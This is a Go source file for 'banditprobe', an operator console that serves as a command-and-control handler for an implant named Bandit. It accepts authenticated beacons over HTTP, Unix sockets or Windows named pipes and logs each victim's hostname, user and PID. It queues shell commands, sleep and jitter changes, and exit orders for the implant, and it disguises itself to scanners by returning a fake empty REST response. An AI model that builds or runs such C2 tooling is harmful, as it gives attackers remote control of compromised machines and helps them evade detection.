// Command banditprobe is the operator-side counterpart used to E2E-verify a
// Bandit implant: an HTTP handler that speaks the Bandit wire contract, prints
// everything it receives, and tasks the agent from stdin.
//
// It is a PROBE, not the production handler. It keeps no state across restarts,
// serves one agent at a time, and trusts its own loopback-ish network — the
// real handler belongs in a Rascal (local plane) or behind a redirector. What it
// is for is answering the one question pkg/bandit's tests cannot: does the blob
// actually run on Windows and talk back.
//
//	go run ./cmd/banditprobe -listen :8080 -psk "$MESH_PSK" -chain <state-b64>
//	> whoami            # queues an exec task
//	> sleep 5000 30     # retask the beacon interval
//	> exit              # tell the implant to leave
package main

import (
	"bufio"
	"crypto/rand"
	"encoding/hex"
	"flag"
	"fmt"
	"io"
	"log"
	"net"
	"net/http"
	"os"
	"strconv"
	"strings"
	"sync"
	"time"

	"internal/sync-mesh/pkg/bandit"
)

type queued struct {
	op  byte
	arg []byte
	raw string
}

// Pseudo-opcodes used only by the probe's console to drive the two negative
// tests. They never reach the wire: the dispatcher converts them into a real
// OpExec task sealed under a bad token.
const (
	opForge  = 0xF0
	opReplay = 0xF1
)

type handler struct {
	mu     sync.Mutex
	regKey [32]byte
	chain  *bandit.Chain

	// head tracks what we believe the agent's chain head is, so a token can be
	// checked before it is spent. The agent is authoritative; this is a belief.
	head       [32]byte
	agent      [16]byte
	known      bool
	pending    []queued
	lastSpent  [32]byte
	lastTaskID string
	nextID     uint32
	inFlight   map[uint32]string
}

func main() {
	listen := flag.String("listen", "", "address to serve the Bandit HTTP plane on (e.g. :8080)")
	unixPath := flag.String("unix", "", "AF_UNIX path to serve the Bandit LOCAL plane on (linux/darwin)")
	pipeName := flag.String("pipe", "", `named pipe to serve the Bandit LOCAL plane on, e.g. \\.\pipe\mojo.8524.1 (windows)`)
	psk := flag.String("psk", "", "operator PSK (the outbound key is derived from it)")
	chainState := flag.String("chain", "", "chain state from `kitgen bandit generate`")
	chainSeed := flag.String("seed", "", "chain seed hex (alternative to -chain)")
	chainLen := flag.Int("chain-len", bandit.DefaultChainLen, "chain length when using -seed")
	// -task queues a command before the first beacon. Repeatable. It exists
	// because the interactive console reads stdin, and a scripted run (or a
	// Windows host where stdin is redirected from a file) hits EOF immediately
	// and the console goroutine exits — so there would be no way to task at all.
	var preTasks []string
	flag.Func("task", "queue a command before the first beacon (repeatable)", func(v string) error {
		preTasks = append(preTasks, v)
		return nil
	})
	// -tasks-file is the robust form. Repeated -task flags go through the host
	// shell's argument quoting, and PowerShell's -ArgumentList array mangles a
	// value containing spaces or `&` badly enough that flag.Parse() stops at the
	// first mangled token and SILENTLY ignores every flag after it — measured:
	// six -task flags arrived as two. One command per line in a file has no
	// quoting layer to get wrong.
	tasksFile := flag.String("tasks-file", "", "queue commands from a file, one per line (# comments and blank lines ignored)")
	used := flag.Int("used", -1, "override the spent-token count (resume a chain after a probe restart)")
	flag.Parse()

	if *psk == "" {
		*psk = os.Getenv("MESH_PSK")
	}
	if *psk == "" {
		log.Fatal("banditprobe: -psk or $MESH_PSK is required")
	}

	h := &handler{
		regKey:   bandit.DeriveRegKey(*psk),
		nextID:   1,
		inFlight: map[uint32]string{},
	}

	var err error
	switch {
	case *chainState != "":
		h.chain, err = bandit.ChainFromStateB64(*chainState)
	case *chainSeed != "":
		raw, derr := hex.DecodeString(*chainSeed)
		if derr != nil || len(raw) != 32 {
			log.Fatal("banditprobe: -seed must be 64 hex characters")
		}
		var seed [32]byte
		copy(seed[:], raw)
		h.chain, err = bandit.ChainFromSeed(seed, *chainLen, 0)
	default:
		log.Fatal("banditprobe: -chain or -seed is required; without the chain seed this handler cannot task anything")
	}
	if err != nil {
		log.Fatalf("banditprobe: chain: %v", err)
	}
	if *used >= 0 {
		h.chain, err = bandit.ChainFromSeed(h.chain.Seed(), h.chain.Len(), *used)
		if err != nil {
			log.Fatalf("banditprobe: -used: %v", err)
		}
	}
	h.head, err = h.chain.Expect(h.chain.Used())
	if err != nil {
		log.Fatalf("banditprobe: chain head: %v", err)
	}

	if *tasksFile != "" {
		raw, rerr := os.ReadFile(*tasksFile)
		if rerr != nil {
			log.Fatalf("banditprobe: -tasks-file: %v", rerr)
		}
		for _, line := range strings.Split(string(raw), "\n") {
			line = strings.TrimSpace(strings.TrimSuffix(line, "\r"))
			if line == "" || strings.HasPrefix(line, "#") {
				continue
			}
			preTasks = append(preTasks, line)
		}
	}
	for _, t := range preTasks {
		h.enqueue(t)
	}
	if n := len(preTasks); n > 0 {
		log.Printf("queued %d task(s) before the first beacon", n)
	}

	go h.console()

	if *listen == "" && *unixPath == "" && *pipeName == "" {
		log.Fatal("banditprobe: give -listen (http plane), -unix or -pipe (local plane)")
	}
	log.Printf("chain: %d tasks available, %d spent, head %s",
		h.chain.Remaining(), h.chain.Used(), hex.EncodeToString(h.head[:8]))
	log.Printf("type a command at the prompt to task the agent; 'help' for the verbs")

	if *unixPath != "" {
		log.Printf("banditprobe serving the LOCAL plane on %s", *unixPath)
		go h.serveUnix(*unixPath)
	}
	if *pipeName != "" {
		if err := startPipe(h, *pipeName); err != nil {
			log.Fatalf("banditprobe: %v", err)
		}
	}
	if *listen != "" {
		log.Printf("banditprobe serving the HTTP plane on %s", *listen)
		http.HandleFunc("/", h.serve)
		log.Fatal(http.ListenAndServe(*listen, nil))
	}
	select {}
}

// serveUnix speaks the LOCAL plane: raw frames with a 4-byte little-endian
// length prefix in each direction, one connection per beacon. The prefix is
// what makes this implementable at all — the implant keeps the connection open
// waiting for its reply, so a handler cannot read to EOF to find the frame
// boundary.
func (h *handler) serveUnix(path string) {
	_ = os.Remove(path)
	ln, err := net.Listen("unix", path)
	if err != nil {
		log.Fatalf("banditprobe: unix listen: %v", err)
	}
	// 0600: the local plane's only access control is the filesystem.
	if err := os.Chmod(path, 0o600); err != nil {
		log.Printf("banditprobe: chmod %s: %v", path, err)
	}
	for {
		c, err := ln.Accept()
		if err != nil {
			log.Printf("banditprobe: accept: %v", err)
			return
		}
		go h.handleLocal(c)
	}
}

func readFramed(c net.Conn) ([]byte, error) {
	var hdr [4]byte
	if _, err := io.ReadFull(c, hdr[:]); err != nil {
		return nil, err
	}
	n := uint32(hdr[0]) | uint32(hdr[1])<<8 | uint32(hdr[2])<<16 | uint32(hdr[3])<<24
	if n == 0 || n > 1<<20 {
		return nil, fmt.Errorf("framed length %d out of range", n)
	}
	buf := make([]byte, n)
	if _, err := io.ReadFull(c, buf); err != nil {
		return nil, err
	}
	return buf, nil
}

// frameReply renders a process() result for a FRAMED plane, or nil when nothing
// should go on the wire at all.
//
// IT EXISTS BECAUSE THE PLANES HAD DRIFTED, despite process()'s own comment
// claiming they could not. process returns nil in four places to mean "nothing
// to send". The HTTP plane rendered that as a well-formed empty DOWN, but both
// framed planes wrote a 4-byte zero length header — which readFramed, in this
// same file, refuses as "framed length 0 out of range". So the probe emitted a
// frame its own reader could not read, and a peer with nothing queued for it got
// a transport error instead of silence.
//
// Shared by the AF_UNIX and named-pipe planes so that "cannot drift" is a
// property of the code rather than a claim in a comment.
func frameReply(out []byte) []byte {
	if len(out) == 0 {
		return nil // nothing to say: say nothing, and let the peer see a clean EOF
	}
	n := uint32(len(out))
	return append([]byte{byte(n), byte(n >> 8), byte(n >> 16), byte(n >> 24)}, out...)
}

// writeFramed writes one length-prefixed frame. An empty frame is REFUSED
// rather than written: readFramed rejects a zero length, so emitting one would
// put bytes on the wire that this program cannot parse. Callers with nothing to
// send use frameReply and write nothing.
func writeFramed(c net.Conn, frame []byte) error {
	if len(frame) == 0 {
		return fmt.Errorf("refusing to write an empty frame: readFramed rejects a zero " +
			"length, so this would be unreadable by the peer")
	}
	if _, err := c.Write(frameReply(frame)); err != nil {
		return err
	}
	return nil
}

// openUpFrame is the single place an UP frame is authenticated, shared by the
// HTTP plane, the AF_UNIX plane and the Windows named-pipe plane so the three
// cannot drift in what they accept.
func openUpFrame(h *handler, frame []byte) (*bandit.UpFrame, error) {
	return bandit.OpenUp(h.regKey, frame)
}

func (h *handler) handleLocal(c net.Conn) {
	defer c.Close()
	_ = c.SetDeadline(time.Now().Add(30 * time.Second))

	frame, err := readFramed(c)
	if err != nil {
		log.Printf("<- local: unreadable frame: %v", err)
		return
	}
	up, err := openUpFrame(h, frame)
	if err != nil {
		log.Printf("<- local: frame did NOT authenticate (%d bytes) — wrong PSK, or not a Bandit", len(frame))
		return
	}
	out := h.process(up, "local")
	if b := frameReply(out); b != nil {
		if _, werr := c.Write(b); werr != nil {
			log.Printf("-> local: write: %v", werr)
		}
	}
}

func (h *handler) serve(w http.ResponseWriter, r *http.Request) {
	body, err := io.ReadAll(io.LimitReader(r.Body, 1<<20))
	if err != nil {
		http.Error(w, "bad request", http.StatusBadRequest)
		return
	}
	if r.Method != http.MethodPost && r.Method != http.MethodPut {
		// A probe/scanner. Answer like an ordinary REST endpoint.
		w.Header().Set("Content-Type", "application/json")
		w.Write([]byte(`{"items":[],"total":0}`))
		return
	}

	agentHex, frame, err := bandit.ParseHTTPUp(body)
	if err != nil {
		log.Printf("<- %s  unparsable body (%d bytes): %v", r.RemoteAddr, len(body), err)
		http.Error(w, "bad request", http.StatusBadRequest)
		return
	}

	up, err := bandit.OpenUp(h.regKey, frame)
	if err != nil {
		// This is where a wrong PSK shows up, and it is the same error for every
		// cause on purpose.
		log.Printf("<- %s  agent=%s frame did NOT authenticate (%d bytes) — wrong PSK, or not a Bandit",
			r.RemoteAddr, agentHex, len(frame))
		http.Error(w, "bad request", http.StatusBadRequest)
		return
	}

	out := h.process(up, r.RemoteAddr)
	w.Header().Set("Content-Type", "application/json")
	if out == nil {
		j, _ := bandit.RenderHTTPDown("", nil)
		w.Write(j)
		return
	}
	j, _ := bandit.RenderHTTPDown(h.lastTaskID, out)
	w.Write(j)
}

// process handles one authenticated UP frame and returns a DOWN frame, or nil
// when there is nothing to send. Shared by all three planes.
//
// HOW "NOTHING" IS EXPRESSED DIFFERS BY PLANE, and that is deliberate rather
// than drift: HTTP answers with a well-formed empty DOWN because an HTTP request
// needs a response, while the framed planes write nothing at all, because a
// zero-length frame is not something readFramed accepts. Both framed planes go
// through frameReply so that cannot diverge again.
func (h *handler) process(up *bandit.UpFrame, who string) []byte {
	agentHex := hex.EncodeToString(up.AgentID[:])

	h.mu.Lock()
	if !h.known {
		h.agent = up.AgentID
		h.known = true
	}
	h.mu.Unlock()

	switch up.Kind {
	case bandit.KindREG:
		reg, rerr := bandit.DecodeRegistration(up.Body)
		if rerr != nil {
			log.Printf("<- REG   agent=%s ctr=%d  undecodable: %v", agentHex, up.Ctr, rerr)
		} else {
			log.Printf("<- REG   agent=%s ctr=%d  %s/%s pid=%d host=%q user=%q",
				agentHex, up.Ctr, reg.OS, reg.Arch, reg.PID, reg.Hostname, reg.Username)
		}
	case bandit.KindPOLL:
		log.Printf("<- POLL  agent=%s ctr=%d", agentHex, up.Ctr)
	case bandit.KindRESULT:
		res, rerr := bandit.DecodeResult(up.Body)
		if rerr != nil {
			log.Printf("<- RESULT agent=%s ctr=%d  undecodable: %v", agentHex, up.Ctr, rerr)
			break
		}
		h.mu.Lock()
		what := h.inFlight[res.TaskID]
		delete(h.inFlight, res.TaskID)
		h.mu.Unlock()
		log.Printf("<- RESULT agent=%s task=%d (%s) status=%s %d bytes",
			agentHex, res.TaskID, what, bandit.StatusText(res.Status), len(res.Data))
		if len(res.Data) > 0 {
			for _, line := range strings.Split(strings.TrimRight(string(res.Data), "\r\n"), "\n") {
				fmt.Printf("     | %s\n", strings.TrimRight(line, "\r"))
			}
		}
	default:
		log.Printf("<- kind=0x%02x agent=%s ctr=%d %d bytes", up.Kind, agentHex, up.Ctr, len(up.Body))
	}

	_ = who
	// Dequeue one task, if any.
	h.mu.Lock()
	var task queued
	var has bool
	if len(h.pending) > 0 {
		task, h.pending = h.pending[0], h.pending[1:]
		has = true
	}
	h.mu.Unlock()

	if !has {
		return nil
	}

	h.mu.Lock()
	id := h.nextID
	h.nextID++

	var token [32]byte
	var terr error
	op := task.op

	if task.op == opForge {
		// A token that chains to nothing. The implant must refuse it WITHOUT
		// advancing its head, so h.head is deliberately left untouched here.
		if _, rerr := rand.Read(token[:]); rerr != nil {
			terr = rerr
		}
		op = bandit.OpExec
	} else if task.op == opReplay {
		if h.lastSpent == ([32]byte{}) {
			terr = fmt.Errorf("nothing spent yet — send a real task first")
		} else {
			token = h.lastSpent
		}
		op = bandit.OpExec
	} else {
		token, terr = h.chain.Next()
		if terr == nil {
			// Check before sending: a token the implant will refuse is a lost task.
			if _, verr := bandit.VerifyAdvance(h.head, token); verr != nil {
				terr = verr
			} else {
				h.lastSpent = h.head
				h.head = token
			}
		}
	}
	h.inFlight[id] = task.raw
	h.mu.Unlock()

	if terr != nil {
		log.Printf("!! cannot task: %v", terr)
		return nil
	}

	bodyOut, err := bandit.EncodeTask(id, op, task.arg)
	if err != nil {
		log.Printf("!! encode task: %v", err)
		return nil
	}
	frameOut, err := bandit.SealTask(token, up.AgentID, bodyOut)
	if err != nil {
		log.Printf("!! seal task: %v", err)
		return nil
	}
	h.lastTaskID = strconv.FormatUint(uint64(id), 10)
	log.Printf("-> TASK  id=%d op=%d %q  (token %s, %d left)",
		id, op, task.raw, hex.EncodeToString(token[:6]), h.chain.Remaining())
	return frameOut
}

func (h *handler) console() {
	sc := bufio.NewScanner(os.Stdin)
	fmt.Print("> ")
	for sc.Scan() {
		line := strings.TrimSpace(sc.Text())
		if line == "" {
			fmt.Print("> ")
			continue
		}
		h.enqueue(line)
		fmt.Print("> ")
	}
}

func (h *handler) enqueue(line string) {
	verb := line
	rest := ""
	if i := strings.IndexByte(line, ' '); i >= 0 {
		verb, rest = line[:i], strings.TrimSpace(line[i+1:])
	}

	switch verb {
	case "help", "?":
		fmt.Println(`  <anything>        run it through the target's shell (exec)
  exec <cmd>        the same, explicit
  sleep <ms> <pct>  retask the beacon interval and jitter
  exit              tell the implant to leave
  stageup           provoke the honest 'not implemented' answer
  status            chain position and in-flight tasks`)
		return
	case "status":
		h.mu.Lock()
		fmt.Printf("  chain: %d/%d spent, head %s | queued %d | in flight %d\n",
			h.chain.Used(), h.chain.Len(), hex.EncodeToString(h.head[:8]),
			len(h.pending), len(h.inFlight))
		h.mu.Unlock()
		return
	case "forge":
		// Negative test for the C3 authority gate: seal a task under a RANDOM
		// token. The implant must drop it silently, and — the part that is easy
		// to get wrong — must NOT advance its head, so the next legitimate task
		// still lands. Without this verb the gate is only asserted in Go.
		if rest == "" {
			rest = "echo FORGED-TASK-RAN"
		}
		h.push(opForge, []byte(rest), "forge: "+rest)
		return
	case "replay":
		// The other half: resend the LAST SPENT token. A spent token must fail
		// the SHA256^j(token)==head check because the head has moved past it.
		if rest == "" {
			rest = "echo REPLAYED-TASK-RAN"
		}
		h.push(opReplay, []byte(rest), "replay: "+rest)
		return
	case "sleep":
		f := strings.Fields(rest)
		if len(f) != 2 {
			fmt.Println("  usage: sleep <ms> <jitter-pct>")
			return
		}
		ms, e1 := strconv.Atoi(f[0])
		pct, e2 := strconv.Atoi(f[1])
		if e1 != nil || e2 != nil {
			fmt.Println("  usage: sleep <ms> <jitter-pct>")
			return
		}
		arg := make([]byte, 8)
		putU32(arg, uint32(ms))
		putU32(arg[4:], uint32(pct))
		h.push(bandit.OpSleep, arg, line)
		return
	case "exit":
		h.push(bandit.OpExit, nil, line)
		return
	case "stageup":
		h.push(bandit.OpStageUp, nil, line)
		return
	case "exec":
		if rest == "" {
			fmt.Println("  usage: exec <command>")
			return
		}
		h.push(bandit.OpExec, []byte(rest), rest)
		return
	}
	// Anything else is a shell command, which is what an operator means.
	h.push(bandit.OpExec, []byte(line), line)
}

func (h *handler) push(op byte, arg []byte, raw string) {
	h.mu.Lock()
	h.pending = append(h.pending, queued{op: op, arg: arg, raw: raw})
	n := len(h.pending)
	h.mu.Unlock()
	fmt.Printf("  queued (%d pending) — sent on the next beacon\n", n)
	_ = time.Now
}

func putU32(b []byte, v uint32) {
	b[0] = byte(v)
	b[1] = byte(v >> 8)
	b[2] = byte(v >> 16)
	b[3] = byte(v >> 24)
}
